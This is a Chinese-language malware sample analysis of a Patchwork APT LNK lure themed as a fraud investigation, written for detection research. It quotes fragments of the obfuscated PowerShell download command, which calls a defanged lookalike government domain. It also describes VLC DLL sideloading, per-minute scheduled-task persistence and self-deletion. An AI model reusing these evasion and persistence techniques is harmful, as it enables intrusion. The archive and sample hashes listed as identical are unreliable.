---
title: "APT 2025-12 南亚 Patchwork 内部舞弊恐吓 LNK Suspected_Internal_Fraud.lnk（仿巴基斯坦内阁域名 + 单引号拆词 + VLC DLL 侧载实样）"
type: sample-analysis
track: "APT攻击"
platform: "Windows"
family: "Patchwork-VLCSideload-LNK"
sha256: "79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7"
first_seen: "2025-12-09"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\79192cba1c7037e1\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip"
parent_page: "[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载.md"
attack_surface: ["Windows-LNK-PowerShell-Execution", "Windows-VLC-DLL-Sideloading", "Windows-Schtasks-Persistence"]
coercion_mechanisms: ["suspected-internal-fraud-audit-panic", "msedge-pdf-icon-masquerade", "foreground-real-pdf-decoy-display"]
evasion_techniques: ["single-quote-powershell-cmdlet-fragmentation", "vlc-exe-libvlc-dll-sideloading-in-tasks", "pakistani-cabinet-division-lookalike-domain", "self-erasing-lnk-wildcard-cleanup"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# APT 2025-12 南亚 Patchwork 内部舞弊恐吓 LNK Suspected_Internal_Fraud.lnk（仿巴基斯坦内阁域名 + 单引号拆词 + VLC DLL 侧载实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7` |
| **归档 SHA-256（MalwareBazaar）** | `79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7` |
| **原始文件名 / 类型** | `Suspected_Internal_Fraud.lnk` / `lnk`（`4,240` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Windows` / `Patchwork-VLCSideload-LNK` |
| **首次捕获日期 / 情报标签** | `2025-12-09` / `apt, lnk, Patchwork` |
| **本地解包实样路径** | [79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/79192cba1c7037e1/79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\79192cba1c7037e1\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.lnk`) |
| **本地原始加密归档路径** | [79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\79192cba1c7037e1fe15dbf50bb2b3a96e53a85fbcbd2ce229af0efacdcb73c7.zip`) |
| **挂载父页面** | [[[APT] Patchwork（Dropping Elephant）假无人机学术会议LNK与VLC侧载]] |

## 2. 实样深度逆向摘要

2025-12-09 实时捕获的南亚背景 **`Patchwork`（Dropping Elephant）** 经典内审恐吓鱼叉实样 **`Suspected_Internal_Fraud.lnk`**（4,240 字节，图标刻意伪装为 `msedge.exe` PDF 图标）。其 UTF-16LE 命令行堪称反检测工程范本：全线采用 **PowerShell 空单引号拆词混淆**（`iw''r`、`s''ap''s`、`r''e''n`、`c''p''i`、`&(g''cm sch*) /c''r''e''a''te`、`e''r''a''s''e *d.?n?`），从仿冒巴基斯坦政府内阁司域名 **`cabinetdivisionpakgov[.]org`** 下载三件套——前台立即展示真实掩护文档 `Suspected_Internal_Fraud.pdf`，后台则将白程序 **`vlc.exe`** 与恶意 **`libvlc.dll`** 改名落盘至 `C:\Windows\Tasks\`，创建每分钟执行的假系统计划任务 **`WindowsErrorReport`** 并借通配符自毁原始 `.lnk`！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`lnk` / `4,240` 字节
- **文件头魔数**：`0x4c000000`
- 完整还原全链 PowerShell 拆词命令行：`iw''r hxxps://cabinetdivisionpakgov[.]org/...` 分别拉取 `Suspected_Internal_Fraud.pdf`、`lama -> vlc.exe` 与 `lake -> libvlc.dll`，并创建 `/Sc minute /tn WindowsErrorReport /tr C:\Windows\Tasks\vlc /f`。
- 经典白加黑 DLL 侧载 + 心理恐吓双重协同：“涉嫌内部舞弊调查”制造极高点击紧迫感，VLC 白程序签名则绕过静态白名单防护。

## 4. 真实诱导与攻击链还原

以“涉嫌内部舞弊调查”发送仿 Edge PDF 图标 `.lnk` -> 双击瞬间弹出真 PDF 消除怀疑 -> 后台用空单引号拆词绕过命令行规则，从伪巴政府域名拉取 `vlc.exe`+`libvlc.dll` 写入 `Windows\Tasks` -> 注册每分钟执行的 `WindowsErrorReport` 持久化并擦除原 `.lnk`。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 规范化剥离 PowerShell 空引号 `''` 后直接命中 `iwr + ren *vlc.exe + schtasks /Sc minute + erase *d.?n?`；`HSDR` 在 `powershell.exe` 向 `C:\Windows\Tasks\` 写入可执行文件并注册每分钟任务时实时阻断。
